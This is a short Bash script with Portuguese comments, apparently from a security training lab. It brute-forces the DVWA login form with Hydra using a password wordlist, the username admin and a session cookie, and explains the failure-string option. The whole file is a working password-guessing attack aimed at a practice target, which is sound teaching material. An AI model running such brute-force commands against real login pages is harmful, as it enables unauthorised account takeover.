#!/usr/bin/env bash
# Cenário 2: força bruta no formulário de login do DVWA com Hydra.
# Uso: ./02-dvwa-hydra.sh <IP_DO_ALVO>
# Pré-requisitos no DVWA: Security = low. Capture o cookie PHPSESSID no navegador
# (F12 -> Application -> Cookies) e substitua abaixo.
set -euo pipefail
ALVO="${1:?Informe o IP do alvo}"
DIR="$(dirname "$0")/.."
COOKIE="PHPSESSID=COLE_AQUI; security=low"

hydra -l admin -P "$DIR/wordlists/senhas.txt" "$ALVO" http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=incorrect:H=Cookie: $COOKIE"
# F=incorrect -> texto que aparece quando a senha está ERRADA.
